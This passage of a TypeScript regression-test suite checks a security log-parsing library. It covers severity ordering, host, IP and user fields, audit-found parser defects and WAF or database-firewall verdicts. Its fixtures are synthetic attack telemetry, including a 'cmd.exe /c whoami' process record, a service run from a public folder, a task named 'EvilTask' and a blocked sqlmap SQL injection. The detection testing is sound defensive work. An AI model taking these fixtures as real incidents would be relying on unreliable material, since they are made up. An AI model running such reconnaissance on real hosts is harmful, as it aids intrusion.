  for (const line of jsonLines) {
    let base: any; try { base = JSON.parse(line); } catch { continue; }
    let r0: any; try { r0 = parseLogLine(line); } catch { continue; }
    const pu = String(r0?.parserUsed ?? "");
    if (!pu || pu === "raw" || pu === "error" || pu === "json") continue;
    const paths: string[] = []; sevPaths(base, "", paths);
    for (const kp of paths.slice(0, 4)) {
      const seen: Array<[string, string]> = [];
      let claimed = true;
      for (const w of LADDER) {
        const clone = JSON.parse(line); setAt(clone, kp, w);
        let r: any;
        try { r = parseLogLine(JSON.stringify(clone)); } catch { claimed = false; break; }
        // Only compare within ONE parser: a severity change that hands the record
        // to a different parser is a routing question, not a grading one.
        if (String(r?.parserUsed) !== pu) { claimed = false; break; }
        seen.push([w, String(r?.level)]);
      }
      if (!claimed || seen.length !== LADDER.length) continue;
      ladders++;
      for (let i = 1; i < seen.length; i++) {
        const prev = RANK[seen[i - 1][1]], cur = RANK[seen[i][1]];
        if (prev === undefined || cur === undefined) continue;
        if (cur > prev) {
          inversions.push(`${pu} ${kp}: ` + seen.map(([w, l]) => `${w}=>${l}`).join(" "));
          break;
        }
      }
      if (inversions.length > 30) break;
    }
    if (inversions.length > 30) break;
  }
  if (inversions.length === 0) {
    ok(ladders > 150,
      `3at: the ladder actually ran (${ladders} parser/field ladders) — a scan over nothing passes vacuously`);
  }
  ok(inversions.length === 0,
    `3at: no parser grades a lower severity above a higher one ` +
    `(${inversions.length}: ${inversions.slice(0, 3).join(" | ")})`);
  console.log(`\n  severity ladders: ${ladders} probed, ${inversions.length} inversions`);
}


// ── 3au. A record that carries a canonical field must not leave it empty ───
// Sweep every corpus record for values sitting under an unambiguous key —
// src_ip, dst_ip, dest_port, protocol, hostname — and check the parser actually
// put them in the matching NormalizedLog slot. These are the pivot and grouping
// entities: a threshold rule counting per host cannot fill a window whose group
// key is null, and an IDS alert with no destination cannot be joined to the
// firewall record for the same flow.
//
// The sweep found 27. The largest cluster was five Windows parsers — Sysmon,
// logon, process-create, service-install, scheduled-task — that read `Computer`
// but not `Hostname`. NXLog's im_msvistalog, the most common Windows shipper,
// emits the latter, so an entire NXLog-shipped estate arrived with hostname NULL
// and `source` collapsed to a literal, putting the whole fleet in one bucket.
// The PowerShell 4104 parser had already been given that spelling; its siblings
// had not.
//
// A RATCHET, not a zero: 16 of the 27 are adjudicated false positives that the
// scan cannot distinguish structurally — `accountName` holding a tenant
// ("Contoso Ltd"), `actor` holding a threat actor ("Mirai"), `username` holding
// the literal "N/A", `ip` naming a SCAN TARGET (Nuclei, Censys) which belongs in
// destinationIp, `http.hostname` naming the requested site rather than the
// sensor, and guard-derived fixtures whose values are "x"/"v1". The ceiling
// stops the number growing; it does not claim the remainder are bugs.
{
  const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
  const corpus: string[] = [];
  for (const f of fs.readdirSync(dir)) {
    if (!f.endsWith(".json")) continue;
    let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
    const arr = Array.isArray(j) ? j : (j.cases || j.lines || []);
    for (const c of arr) {
      const l = typeof c === "string" ? c : c?.line;
      if (typeof l !== "string" || !l.trim().startsWith("{")) continue;
      // Guard-derived fixtures fill every string field with "x"/"v1" and then
      // append one realistic value, so they manufacture a "gap" out of a
      // parser correctly preferring its primary key. Every other sweep in this
      // file already skips them; this one counted them.
      if (/"v1"|=v1\b|X1"|:\s*"x"/.test(l) || /^gen-/.test(String((c as any)?.label ?? ""))) continue;
      corpus.push(l);
    }
  }
  const IPV4 = /^(?:(?:25[0-5]|2[0-4]\d|[01]?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|[01]?\d?\d)$/;
  const isIp = (v: any) => typeof v === "string" && (IPV4.test(v) || (v.includes(":") && /^[0-9a-fA-F:.]+$/.test(v) && v.length > 3));
  const GUIDISH = /^[0-9a-f]{8}-[0-9a-f]{4}-|^[0-9a-f]{24,}$|^\d+$/i;
  const SLOTS: Array<{ slot: string; key: RegExp; usable: (v: any) => boolean }> = [
    { slot: "sourceIp", key: /^(src_?ip|source_?ip|client_?ip|caller_?ip|callerIpAddress|remote_?addr|srcaddr|sourceIPAddress|ipAddress|ip)$/i, usable: isIp },
    { slot: "destinationIp", key: /^(dst_?ip|dest_?ip|destination_?ip|target_?ip|server_?ip|dstaddr|destinationIp)$/i, usable: isIp },
    // `account_?name` used to be here and it was the gate asking for the wrong
    // thing. In SaaS and cloud telemetry an account name is the TENANT — New
    // Relic's "Acme Production", SentinelOne Ranger's accountName — not a
    // person, so this demanded that an organisation be filed as the principal.
    // New Relic actually complied, and every alert from it answered "who
    // triggered this" with the company. A product that means a person spells it
    // user / username / login / principal / actor / upn, all of which remain.
    // A vendor placeholder is not a principal — `username: "N/A"` is the record
    // saying it does not know, and a parser that declines it is right. Same
    // vocabulary normalizeAction already refuses to file as a verdict.
    { slot: "user", key: /^(user|username|user_?name|userPrincipalName|upn|actor|login|principal)$/i,
      usable: (v) => typeof v === "string" && v.length > 1 && v.length < 128 && !GUIDISH.test(v)
        && !/^(?:n\/?a|unknown|unspecified|none|null|nil|-{1,3}|\?+)$/i.test(v.trim()) },
    { slot: "port", key: /^(dst_?port|dest_?port|destination_?port|server_?port|dport)$/i,
      usable: (v) => (typeof v === "number" || /^\d+$/.test(String(v))) && Number(v) > 0 && Number(v) <= 65535 },
    { slot: "hostname", key: /^(hostname|host_?name|computer|computer_?name|device_?name|machine_?name|endpoint_?hostname)$/i,
      usable: (v) => typeof v === "string" && v.length > 1 && v.length < 200 },
    { slot: "protocol", key: /^(protocol|proto|transport)$/i,
      usable: (v) => typeof v === "string" && /^(tcp|udp|icmp|tcp6|udp6)$/i.test(v) },
  ];
  const leaves = (obj: any, prefix: string, out: Array<[string, any]>, depth = 0): void => {
    if (!obj || typeof obj !== "object" || depth > 4) return;
    for (const k of Object.keys(obj)) {
      const p = prefix ? prefix + "." + k : k;
      const v = obj[k];
      if (v !== null && typeof v === "object") { if (!Array.isArray(v)) leaves(v, p, out, depth + 1); }
      else out.push([p, v]);
    }
  };

  const gaps: string[] = [];
  const seen = new Set<string>();
  let candidates = 0;
  for (const line of corpus) {
    let base: any; try { base = JSON.parse(line); } catch { continue; }
    let r: any; try { r = parseLogLine(line); } catch { continue; }
    const pu = String(r?.parserUsed ?? "");
    if (!pu || pu === "raw" || pu === "error" || pu === "json") continue;
    const flat: Array<[string, any]> = []; leaves(base, "", flat);
    for (const s of SLOTS) {
      for (const [p, v] of flat) {
        const leaf = p.split(".").pop() || "";
        if (!s.key.test(leaf) || !s.usable(v)) continue;
        // `http.hostname` is the HOST HEADER — the site that was requested —
        // not the machine that emitted the record. Suricata carries both and
        // is right to keep them apart; the leaf name alone cannot tell.
        if (s.slot === "hostname" && /^(?:http|https|request|url|uri|tls|dns)\./i.test(p)) continue;
        // `actor` on a THREAT-INTEL record names a botnet or campaign, not a
        // principal: GreyNoise's `actor: "Mirai"` is the family attributed to a
        // scanning IP. That parser already files it as `fields.threat_actor`,
        // which is where it belongs — filing "Mirai" as a user would be the
        // same type confusion as the tenant-name-as-principal fixed earlier.
        if (s.slot === "user" && leaf.toLowerCase() === "actor"
            && (r as any)?.fields?.threat_actor !== undefined) continue;
        candidates++;
        const got = (r as any)[s.slot];
        if (got !== undefined && got !== null && String(got) !== "") break;
        // An address that landed in the OTHER address slot was not dropped — it
        // was placed, and this gate is about values left empty. The header
        // already adjudicates this shape for scan targets (Nuclei, Censys, where
        // a bare `ip` is the thing being scanned); Dragos is the same case from
        // the OT side, where `asset.ip` is the monitored device an alert is
        // ABOUT — the PLC that was written to — and calling it the source
        // inverts the direction and makes the victim look like the attacker.
        // Checking the sibling slot decides that structurally instead of
        // spending ratchet headroom on it.
        if (s.slot === "sourceIp" || s.slot === "destinationIp") {
          const other = s.slot === "sourceIp" ? (r as any).destinationIp : (r as any).sourceIp;
          if (other !== undefined && other !== null && String(other) === String(v)) break;
        }
        const id = pu + "|" + s.slot;
        if (seen.has(id)) break;
        seen.add(id);
        gaps.push(`${pu}.${s.slot} <- ${p}`);
        break;
      }
    }
  }
  ok(candidates > 300,
    `3au: the sweep found slot candidates to check (${candidates}) — a sweep over nothing passes vacuously`);
  const SLOT_GAP_CEILING = 0;   // may only shrink; see the adjudication above
  ok(gaps.length <= SLOT_GAP_CEILING,
    `3au: parsers leaving a canonical slot empty ${gaps.length} <= ceiling ${SLOT_GAP_CEILING} ` +
    `(new: ${gaps.slice(0, 4).join(", ")})`);
  if (gaps.length < SLOT_GAP_CEILING) {
    fails.push(`3au: LOWER THE RATCHET — slot gaps are ${gaps.length}, ceiling still ${SLOT_GAP_CEILING}`);
    failed++;
  }
  console.log(`\n  canonical slots: ${candidates} candidates, ${gaps.length} left empty`);

  // The Windows cluster, behaviourally: NXLog's spelling must reach hostname.
  const nx = (over: any) => JSON.stringify({
    EventTime: "2026-08-10T09:00:00Z", Hostname: "FIN-DC-01", Channel: "Security",
    SourceName: "Microsoft-Windows-Security-Auditing", AccountName: "jrivera", Domain: "ACME", ...over,
  });
  for (const [what, rec] of [
    ["process-create", nx({ EventID: 4688, NewProcessName: "C:\\Windows\\System32\\cmd.exe", CommandLine: "cmd.exe /c whoami", SubjectUserName: "jrivera" })],
    ["logon", nx({ EventID: 4624, TargetUserName: "svc_backup", LogonType: "3", IpAddress: "10.4.2.19" })],
    ["service-install", nx({ EventID: 7045, Channel: "System", param1: "UpdateSvc", param2: "C:\\Users\\Public\\svc.exe", SubjectUserName: "SYSTEM" })],
    ["scheduled-task", nx({ EventID: 4698, TaskName: "\\Microsoft\\Windows\\EvilTask", SubjectUserName: "jrivera" })],
    ["sysmon", nx({ EventID: 1, Channel: "Microsoft-Windows-Sysmon/Operational", Image: "C:\\Windows\\System32\\cmd.exe", CommandLine: "cmd /c whoami", User: "ACME\\jrivera" })],
  ] as const) {
    const r: any = parseLogLine(rec);
    ok(r?.hostname === "FIN-DC-01",
      `3au: an NXLog-shipped ${what} names its host (got ${JSON.stringify(r?.hostname)})`);
  }
}


// ── 3av. Build-45 adversarial audit — the six findings, held down ─────────
// An external adversarial audit of Build 45 reported six parser defects, one
// P1. Every one of them is already fixed on main (commits bebeb2d and 5e6ea56)
// — and NEITHER commit shipped a regression test, so all six could return
// unnoticed. The audit's own remediation text asks for exactly this: "the
// regression suite must include the three negative examples above". These are
// the audit's verbatim reproductions.
{
  // ── B45-ADV-01 (P1): source-attribution integrity ───────────────────────
  // A non-Windows line that merely CONTAINS a well-known Event ID was being
  // classified as an authoritative Windows Security event, with the Windows
  // meaning of that number invented on top: a network appliance reporting
  // "port state changed" became "User account locked out" at level error. That
  // is fabricated security telemetry — false logons, false process creations,
  // false lockouts, poisoned UEBA profiles and incident timelines.
  for (const [what, line] of [
    ["custom app", "2026-03-30T10:07:00Z custom-app EventID=4624 session successfully opened for tenant Acme"],
    ["linux service", "2026-03-30T10:07:01Z linux-service Event ID 4688 worker completed job 4688"],
    ["network appliance", "2026-03-30T10:07:02Z network-appliance EventID:4740 port state changed"],
  ] as const) {
    const r: any = parseLogLine(line);
    ok(r?.source !== "windows" && r?.parserUsed !== "windows",
      `3av: a ${what} line carrying a bare Event ID is not claimed as Windows (got ${r?.parserUsed}/${r?.source})`);
    ok(!/logged on|New process created|locked out/i.test(String(r?.message)),
      `3av: …and no Windows event meaning is invented for it (got ${String(r?.message).slice(0, 70)})`);
  }
  // The gate must not have been bought by breaking real Windows telemetry.
  const winXml = `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>`
    + `<Provider Name='Microsoft-Windows-Security-Auditing'/><EventID>4625</EventID>`
    + `<Channel>Security</Channel><Computer>FIN-DC-01</Computer></System><EventData>`
    + `<Data Name='TargetUserName'>jrivera</Data><Data Name='IpAddress'>10.4.2.19</Data></EventData></Event>`;
  for (const [what, line] of [
    ["native XML", winXml],
    ["WEF text", "2026-03-30T10:07:00Z FIN-DC-01 Microsoft-Windows-Security-Auditing 4625 An account failed to log on TargetUserName=jrivera IpAddress=10.4.2.19"],
    ["channel+provider kv", "2026-03-30T10:07:00Z FIN-DC-01 EventID=4624 Channel=Security Provider=Microsoft-Windows-Security-Auditing TargetUserName=svc_backup IpAddress=10.4.2.19 LogonType=3"],
  ] as const) {
    const r: any = parseLogLine(line);
    ok(r?.parserUsed === "windows",
      `3av: a genuine Windows event (${what}) still parses (got ${r?.parserUsed})`);
    ok(r?.category === "authentication",
      `3av: …and keeps its Windows meaning (${what} → ${r?.category})`);
  }

  // ── B45-ADV-02 (P2): PerimeterX is not HUMAN Security ───────────────────
  // PerimeterX is historically part of HUMAN Security, but collapsing the
  // source unconditionally means vendor-specific rule, licence and
  // parser-health logic cannot tell the input product apart.
  const px: any = parseLogLine(JSON.stringify({
    vendor: "perimeterx", message: "blocked bot",
    timestamp: "2026-03-30T10:00:00Z", severity: "high",
  }));
  ok(/perimeterx/i.test(String(px?.source)),
    `3av: a vendor=perimeterx record names PerimeterX as its source (got ${px?.source})`);

  // ── B45-ADV-03 (P2): Pulsar tenancy is not a fixture prefix ─────────────
  // The gate required `persistent://PPL-`, a tenant name invented by a test
  // fixture. Pulsar tenancy is arbitrary, so ordinary broker telemetry was
  // rejected and fell to generic syslog.
  for (const [what, line] of [
    ["ordinary tenant", "2026-03-30T10:00:00Z broker1 pulsar: topic=persistent://acme/prod/orders subscription=sub-1 msg_throughput=1500 pulsar_version=3.2.0"],
    ["fixture tenant", "2026-03-30T10:00:00Z broker1 pulsar: topic=persistent://PPL-tenant/ns/orders subscription=sub-1 msg_throughput=1500 pulsar_version=3.2.0"],
  ] as const) {
    const r: any = parseLogLine(line);
    ok(/pulsar/i.test(String(r?.source)),
      `3av: a canonical Pulsar topic with an ${what} is claimed (got ${r?.parserUsed}/${r?.source})`);
  }

  // ── B45-ADV-04 (P2): event time, not ingest time ────────────────────────
  // Ingest-time substitution changes event ordering, correlation windows,
  // dwell-time analysis and offense timelines: a buffered or replayed record
  // appears to have happened when ExSIEM received it.
  for (const [what, line] of [
    ["Hunters AI", "2026-03-30T10:07:00Z sensor hunters-ai: lead_id=HNT-56789 rule=Lateral_Movement_via_SMB severity=critical src=10.1.1.5 entity=jdoe@corp.com"],
    ["Code42 Incydr", "2026-03-30T10:07:00Z sensor code42 incydr: event_id=C42-78901 type=FILE_EXFILTRATION risk_score=85 user=jdoe@corp.com file_name=Q4.xlsx dest=Dropbox"],
    ["ThreatConnect", "2026-03-30T10:07:00Z sensor threatconnect: indicator_id=TC-11223 type=Address value=192.168.1.1 rating=5 confidence=75 owner=MyOrg threat=APT28"],
    ["Arctic Wolf", "2026-03-30T10:07:00Z sensor arctic-wolf: observation_id=AW-44556 type=Escalation severity=critical tactic=Persistence src_ip=10.5.5.5 user=admin"],
  ] as const) {
    const r: any = parseLogLine(line);
    const iso = new Date(r?.timestamp as any).toISOString();
    ok(iso.startsWith("2026-03-30T10:07:00"),
      `3av: ${what} keeps the SOURCE event time rather than stamping ingest time (got ${iso})`);
  }

  // ── B45-ADV-05 (P2): identifier prefixes are fixture artefacts ──────────
  // These gates required `P81-`, `WS1-` and `M360-` identifier prefixes taken
  // from sample data. Real records whose ids do not happen to start that way
  // fell through to generic parsing, losing actor, endpoint, policy and
  // outcome — a detection coverage gap rather than an overt crash.
  for (const [what, rec, expect] of [
    ["Perimeter 81", { tunnel_id: "tun-77213", user: "bob@corp.com", src_ip: "192.168.1.100",
      network: "Engineering", action: "connected", vpn_protocol: "WireGuard", p81_version: "5.3" }, /perimeter.?81/i],
    ["Workspace ONE", { device_id: "a1b2c3d4-1111", device_model: "Samsung_Galaxy", user: "jane@corp.com",
      event_type: "compliance_check", compliance_status: "non_compliant", enrollment_status: "enrolled" }, /workspace.?one/i],
    ["MaaS360", { device_id: "8890231", device_name: "iPad-hr", user: "hr@corp.com", event: "policy_violation",
      policy: "encrypt_storage", severity: "high", maas360_version: "10.80" }, /maas360/i],
  ] as const) {
    const r: any = parseLogLine(JSON.stringify(rec));
    ok(expect.test(String(r?.source)) || expect.test(String(r?.parserUsed)),
      `3av: a real ${what} record without the fixture id prefix still reaches its parser ` +
      `(got ${r?.parserUsed}/${r?.source})`);
  }
}


// ── 3aw. Four defects found by covering never-exercised parsers ───────────
// 1,283 parser identities have no corpus line at all. Writing realistic records
// for a batch of the named vendors among them — the ones with meaningful ids
// rather than batch stubs — turned up four defects in twelve probes.
{
  // A FAILED VPN authentication read as an ALLOWED one. The unquoted key=value
  // scan stops at the first space, so `msg=Login failed using auth server LDAP`
  // captured exactly "Login" — and BOTH the level and the verdict were derived
  // from that string. A credential-stuffing run against the VPN therefore looked
  // like a series of successful logins. The parser also stamped ingest time;
  // parseLogLine's clamp salvage hides that whenever the line has a leading
  // timestamp, which is why it survived.
  const vpnFail: any = parseLogLine(
    "2026-08-11T09:55:00Z ics01 Ivanti Connect Secure: id=ICS31093 msg=Login failed using auth server LDAP (LDAP). Reason: Failed user=jrivera realm=Corp roles= src=203.0.113.44");
  const vpnOk: any = parseLogLine(
    "2026-08-11T09:56:00Z ics01 Ivanti Connect Secure: id=ICS24807 msg=Primary authentication successful for jrivera/LDAP from 203.0.113.44 user=jrivera realm=Corp");
  // The point is that a failure never reads as a success. It is a failed LOGIN,
  // which is what the brute-force rules count, so `login_failed` is the answer.
  ok(/deny|block|login_failed/i.test(String(vpnFail?.action)),
    `3aw: a FAILED VPN login reads as a failure (got ${vpnFail?.action})`);
  ok(String(vpnOk?.action) !== String(vpnFail?.action),
    `3aw: a successful VPN login does not present the failure's verdict ` +
    `(ok=${vpnOk?.action} fail=${vpnFail?.action})`);
  ok(vpnFail?.level === "warn" && vpnOk?.level === "info",
    `3aw: the failure outranks the success (fail=${vpnFail?.level} ok=${vpnOk?.level})`);
  ok(/failed/i.test(String(vpnFail?.message)),
    `3aw: the whole msg= tail survives, not just its first word (got ${String(vpnFail?.message).slice(0, 60)})`);

  // A MongoDB Atlas admin event was claimed by the Oracle Cloud IAM parser and
  // filed as ORACLE CLOUD IAM — `eventTypeName` is not an Oracle field name, and
  // on its own it claimed any admin-audit record that used the same key.
  const atlas: any = parseLogLine(JSON.stringify({
    atlas_event: true, eventTypeName: "ALERT_CONFIG_DELETED", groupId: "5f2b",
    created: "2026-08-11T09:50:00Z", username: "ops@acme.com",
    remoteAddress: "203.0.113.44", isGlobalAdmin: false, targetUsername: "svc_reader",
  }));
  ok(!/oracle/i.test(String(atlas?.source)),
    `3aw: an Atlas admin event is not filed as Oracle Cloud IAM (got ${atlas?.source})`);
  // …and a genuine OCI record still parses: compartmentId IS Oracle-specific.
  const oci: any = parseLogLine(JSON.stringify({
    eventTypeName: "com.oraclecloud.identitycontrolplane.deleteuser",
    compartmentId: "ocid1.compartment.oc1..aaaa", tenancyId: "ocid1.tenancy.oc1..bbbb",
    eventTime: "2026-08-11T10:10:00Z", principalName: "ops@acme.com",
    ipAddress: "203.0.113.44", message: "DeleteUser succeeded",
  }));
  ok(/oracle/i.test(String(oci?.source)),
    `3aw: a genuine OCI IAM record still parses (got ${oci?.source})`);

  // Guardium identifies the monitored database by ADDRESS as readily as by name;
  // the gate demanded a hostname and rejected the former outright.
  const guard = (server: any) => JSON.stringify({
    policyName: "Sensitive Table Access", categoryName: "PCI", dbUser: "svc_reporting",
    clientIp: "10.4.2.19", sql: "SELECT pan, expiry FROM CARDHOLDER WHERE id=?",
    severity: "HIGH", timestamp: "2026-08-11T09:35:00Z", ...server,
  });
  const byIp: any = parseLogLine(guard({ server_ip: "10.7.1.20" }));
  const byName: any = parseLogLine(guard({ serverHostname: "db-prod-01" }));
  ok(byIp?.source === "ibm-guardium",
    `3aw: a Guardium record naming its server by ADDRESS still parses (got ${byIp?.source})`);
  ok(byName?.source === "ibm-guardium",
    `3aw: …and one naming it by hostname still does too (got ${byName?.source})`);
  ok(byIp?.destinationIp === "10.7.1.20",
    `3aw: the monitored database is the destination of the session (got ${byIp?.destinationIp})`);

  // A Cortex XDR alert named the process and not the detection.
  const xdr: any = parseLogLine(JSON.stringify({
    alert_id: "AL-88213", name: "Suspicious process injection", severity: "high",
    category: "Malware", host_name: "WIN-FIN-0221", host_ip: "10.9.4.12",
    user_name: "ACME\\mchen", action: "BLOCKED", detection_timestamp: 1786104900000,
    mitre_technique_id_and_name: ["T1055 - Process Injection"],
    actor_process_image_name: "winword.exe",
  }));
  ok(/Suspicious process injection/.test(String(xdr?.message)),
    `3aw: the Cortex alert NAME is the detection and reaches the message (got ${String(xdr?.message).slice(0, 80)})`);
  ok(/T1055/.test(String(xdr?.message)),
    "3aw: …along with the MITRE technique the alert carries");
}


// ── 3ax. The extended-syslog template: 896 parsers with no verdict ────────
// 896 parsers in server/parsers/ are instances of ONE template that read
// exactly four things from a line — `severity=`, `msg=`, `src=` and a hostname.
// 893 of them therefore set NO `action` at all and 776 set no `user`. `action`
// is the field 225 shipped rule predicates key on and `user` is a grouping
// entity, so an Oracle AVDF database-firewall record stating
// ACTION_TAKEN=BLOCKED on a CARDHOLDER table arrived with no verdict, no actor,
// no client address, and at `info` — a blocked PCI query filed as routine.
//
// The template's severity regex read only `severity=`, so THREAT_LEVEL / risk
// _level / priority went unread; its source regex read only `src=`, so
// client_ip / CLIENT_HOST / remote_addr went unread.
{
  const avdf: any = parseLogLine(
    '2026-08-11T11:40:00Z avdf01 Oracle AVDF: EVENT_NAME=SELECT DB_USER=APP_RO OS_USER=svc_app ' +
    'CLIENT_HOST=10.4.2.19 TARGET_NAME=PROD_DB OBJECT_NAME=CARDHOLDER ACTION_TAKEN=BLOCKED ' +
    'POLICY_NAME="PCI Sensitive Data" SQL_TEXT="SELECT pan FROM CARDHOLDER" THREAT_LEVEL=HIGH');
  ok(avdf?.action != null && /deny|block/i.test(String(avdf.action)),
    `3ax: a BLOCKED database-firewall action reaches the verdict field (got ${avdf?.action})`);
  ok(avdf?.user === "APP_RO",
    `3ax: the database user is the actor (got ${avdf?.user})`);
  ok(avdf?.sourceIp === "10.4.2.19",
    `3ax: CLIENT_HOST is read as the source address (got ${avdf?.sourceIp})`);
  ok(avdf?.level === "warn",
    `3ax: THREAT_LEVEL=HIGH outranks info (got ${avdf?.level})`);

  // The helpers are EXPLICIT-KEY ONLY and must never infer a verdict from free
  // text. The Build-45 audit's P1 was a parser inventing security meaning from
  // an incidental token; the same mistake here would be worse, because it would
  // apply to 896 sources at once.
  const noVerdict: any = parseLogLine(
    "2026-08-11T11:41:00Z avdf01 Oracle AVDF: EVENT_NAME=SELECT DB_USER=APP_RO TARGET_NAME=PROD_DB " +
    "OBJECT_NAME=ORDERS POLICY_NAME=\"Routine\" THREAT_LEVEL=LOW");
  ok(noVerdict?.action == null,
    `3ax: a line that states no outcome gets no invented verdict (got ${noVerdict?.action})`);
  const prose: any = parseLogLine(
    "2026-08-11T11:42:00Z avdf01 Oracle AVDF: EVENT_NAME=SELECT DB_USER=APP_RO TARGET_NAME=PROD_DB " +
    "OBJECT_NAME=ORDERS COMMENT=\"the blocked list was reviewed and access allowed by policy\" THREAT_LEVEL=LOW");
  ok(prose?.action == null,
    `3ax: the words "blocked" and "allowed" in free text do not become a verdict (got ${prose?.action})`);

  // A placeholder actor must not become a grouping key.
  const na: any = parseLogLine(
    "2026-08-11T11:43:00Z avdf01 Oracle AVDF: EVENT_NAME=SELECT DB_USER=N/A TARGET_NAME=PROD_DB THREAT_LEVEL=LOW");
  ok(na?.user == null,
    `3ax: a literal N/A actor is dropped rather than stored as a user (got ${JSON.stringify(na?.user)})`);
}


// ── 3t. The parser defect ledger is a live count, not a remembered one ─────
// Every confirmed defect is a record in docs/PARSER_DEFECT_LEDGER.json. The
// counts are DERIVED here rather than written down anywhere, because a hand-
// maintained tally drifts the moment two people fix things in parallel — and a
// drifting tally is worse than none: it reports progress that did not happen.
// OPEN_CEILING is a one-way ratchet. Fixing a defect means flipping its status
// and lowering the ceiling in the same commit; nothing else can lower it, and
// adding a newly-confirmed defect legitimately fails this until the ceiling is
// raised deliberately, which is the point — new debt should be a decision.
{
  const ledgerPath = path.join(process.cwd(), "docs/PARSER_DEFECT_LEDGER.json");
  ok(fs.existsSync(ledgerPath), "3t: the parser defect ledger is committed to the repo");
  const ledger = JSON.parse(fs.readFileSync(ledgerPath, "utf8"));
  const defects: any[] = ledger.defects ?? [];
  ok(Array.isArray(defects) && defects.length > 0, "3t: the ledger holds defect records");

  const LEGAL_STATUS = new Set(["fixed", "open", "dismissed"]);
  const LEGAL_SEVERITY = new Set(["high", "medium", "low"]);
  const malformed = defects.filter(d =>
    typeof d?.id !== "string" || !d.id ||
    !LEGAL_STATUS.has(d?.status) || !LEGAL_SEVERITY.has(d?.severity));
  ok(malformed.length === 0,
    `3t: every ledger record is well-formed (${malformed.length} malformed: ${malformed.slice(0, 3).map(d => d?.id).join(",")})`);

  const ids = defects.map(d => d.id);
  ok(new Set(ids).size === ids.length,
    `3t: no defect is recorded twice (${ids.length - new Set(ids).size} duplicate id(s))`);

  const count = (s: string) => defects.filter(d => d.status === s).length;
  const fixed = count("fixed"), open = count("open"), dismissed = count("dismissed");
  ok(fixed + open + dismissed === defects.length,
    "3t: every defect carries exactly one of the three statuses");

  // Raised 0 -> 1 deliberately. The accepted debt is
  // `five-products-gated-on-invented-version-markers`: Ironscales, FortiSIEM,
  // Devo, AT&T USM and BlackBerry UEM each reach no parser because each is
  // gated on a `<vendor>_version` field no product appears to send. Widening
  // them from here would mean accepting markers invented for the probe records
  // themselves — the exact class 3bv measures — so the debt is recorded until a
  // real schema is available. Last time this ceiling rose it was paid off in
  // the next release; that is the standard it is held to.
  //
  // Raised 1 -> 2. The second entry is
  // `citrix-sharefile-json-gated-on-invented-product-markers`: the ShareFile
  // JSON parser keys on `sharefile_audit_event`, `product: "sharefile"` and
  // `vendor: "citrix"`, none of which the product sends, so a real audit row
  // falls through to the generic JSON fallback. The fallback now keeps the
  // actor and the address (3bx), so the record is no longer silently anonymous
  // — but the parser itself is still unreachable, and inventing a fourth marker
  // to "fix" it would be the same defect wearing a fix's clothes. Recorded as
  // debt until a real ShareFile schema is in hand, held to the same standard.
  //
  // Raised 2 -> 3 for
  // `exchange-message-tracking-reads-a-server-name-into-the-direction-field`,
  // and LOWERED back to 2 in the next release, which is the standard this
  // ceiling is held to. The direction column was being read positionally out of
  // a row whose schema had never been checked — only its column COUNT — so a
  // 33-column export of a different layout returned a server name. The row is
  // now confirmed against the source/event-id vocabularies the parser file
  // already documents as unambiguous, and the identity that depended on it is
  // direction-aware: sender outbound, recipient inbound.
  const OPEN_CEILING = 2;    // may only shrink
  const FIXED_FLOOR = 589;    // may only grow
  ok(open <= OPEN_CEILING,
    `3t: unfixed confirmed defects ${open} <= ceiling ${OPEN_CEILING} (raise it only when newly-confirmed debt is accepted deliberately)`);
  ok(fixed >= FIXED_FLOOR,
    `3t: fixed defects ${fixed} >= floor ${FIXED_FLOOR} (a fix may never be un-fixed)`);
  if (open < OPEN_CEILING) {
    fails.push(`3t: LOWER THE RATCHET — open is ${open}, ceiling still ${OPEN_CEILING}`);
    failed++;
  }

  // A dismissal must say why it is not a defect; a bare "dismissed" is how a
  // real bug gets filed away.
  const mute = defects.filter(d => d.status === "dismissed" && !d.note);
  ok(mute.length === 0,
    `3t: every dismissed defect records why (${mute.map(d => d.id).join(",")})`);

  console.log(`\n  defect ledger: ${fixed} fixed, ${open} open, ${dismissed} dismissed ` +
    `(${defects.length} confirmed; ${Math.round((fixed / (fixed + open)) * 100)}% of live defects closed)`);
}


// ── 3ay. A JSON body behind a syslog header ────────────────────────────────
// A large share of the shared-template sources ship `<header> vendor: {json}`.
// The template's explicit-key reads all used `key=`, which cannot see
// `"key":"value"`, so a Fastly WAF record that BLOCKED a SQL injection reached
// the rule engine at `info` with no verdict and no attacker address.
{
  const waf = `2026-08-11T11:15:00Z sigsci-agent fastly-ngwaf: {"timestamp":"2026-08-11T11:15:00Z","siteName":"acme-prod","remoteIP":"203.0.113.9","method":"POST","path":"/api/login","responseCode":406,"tags":["SQLI"],"agentResponseCode":406,"userAgent":"sqlmap/1.7","action":"blocked"}`;
  const r: any = parseLogLine(waf);
  ok(/^(?:block|quarantine)/i.test(String(r?.action ?? "")),
    `3ay: a JSON-bodied WAF block reaches the verdict field (got ${r?.action})`);
  ok(r?.sourceIp === "203.0.113.9",
    `3ay: the attacker address is read from a JSON key (got ${r?.sourceIp})`);
  ok(r?.level !== "info" && r?.level !== "debug",
    `3ay: a blocked injection does not sit at info (got ${r?.level})`);

  // The same restraint as 3ax, at the JSON spelling: a key whose value SAYS
  // nothing is not a verdict, and prose is still not a verdict.
  const vague: any = parseLogLine(`2026-08-11T11:16:00Z host vendor-waf: {"site":"acme","action":"unknown","msg":"request seen"}`);
  ok(vague?.action === undefined || vague?.action === null || vague?.action === "",
    `3ay: "unknown" is not an outcome (got ${vague?.action})`);
  const prose: any = parseLogLine(`2026-08-11T11:17:00Z host vendor-waf: {"site":"acme","msg":"the request was blocked earlier today by a peer"}`);
  ok(!/^(?:block|quarantine|deny)/i.test(String(prose?.action ?? "")),
    `3ay: "blocked" inside a JSON message string is prose, not a verdict (got ${prose?.action})`);
}


// ── 3az. Four named products that dropped the field they exist to report ───
{
  const bt: any = parseLogLine(`2026-08-11T11:00:00Z pmc01 BeyondTrust Privilege Management: EventType=ProcessLaunch Result=Denied User=ACME\\jrivera Host=WIN-WKS-0442 Application=C:\\Users\\jrivera\\Downloads\\setup.exe PolicyName="Block-Unsigned" Reason="Publisher not trusted"`);
  ok(/^(?:block|quarantine|deny)/i.test(String(bt?.action ?? "")),
    `3az: BeyondTrust — a REFUSED privileged launch carries a verdict (got ${bt?.action})`);
  ok(bt?.hostname === "WIN-WKS-0442",
